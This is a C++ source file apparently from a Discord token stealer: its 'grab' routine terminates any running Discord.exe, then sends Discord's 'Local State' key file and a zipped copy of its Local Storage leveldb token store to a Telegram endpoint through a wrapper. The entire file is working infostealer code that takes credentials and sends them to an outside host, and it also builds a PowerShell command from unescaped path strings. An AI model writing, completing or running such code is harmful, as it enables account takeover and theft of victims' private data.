#include "../wrappers/telegramwrapper.h"
#include "../debug.h"

#include <string>
#include <filesystem>
#include <cstdlib>
#include <Windows.h>
#include <TlHelp32.h>
#include <thread>

namespace fs = std::filesystem;

namespace grab {
    int zipDirectory(const std::string& dirPath, const std::string& outputZip) {
        std::string cmd = "powershell -Command \"Compress-Archive -Path '" + dirPath + "\\*' -DestinationPath '" + outputZip + "' -Force\"";
        return std::system(cmd.c_str());
    }

    void GetDiscordFolder() {
        const char* appDataEnv = std::getenv("APPDATA");
        const char* tempEnv = std::getenv("TEMP");

        if (!appDataEnv || !tempEnv) return;

        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(PROCESSENTRY32);
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

        Process32First(snap, &pe);

        do {
            if (strcmp(pe.szExeFile, "Discord.exe") == 0) {
                HANDLE discord = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (discord == NULL) continue;

                if (TerminateProcess(discord, 1)) {
                    Debug::Log("Process terminated");
                }
                else {
                    Debug::Log("Failed to terminate process");
                }

                CloseHandle(discord);
            }
        } while (Process32Next(snap, &pe));

        fs::path discordState = fs::path(appDataEnv) / "discord" / "Local State";
        fs::path discordStorage = fs::path(appDataEnv) / "discord" / "Local Storage" / "leveldb";

        if (!fs::exists(discordState)) return;
        if (!fs::exists(discordStorage)) return;

        Telegram::PostFile(discordState.string());

        fs::path out = fs::path(tempEnv) / "juni_discord.zip";

        zipDirectory(discordStorage.string(), out.string());
        Telegram::PostFile(out.string());
    }
}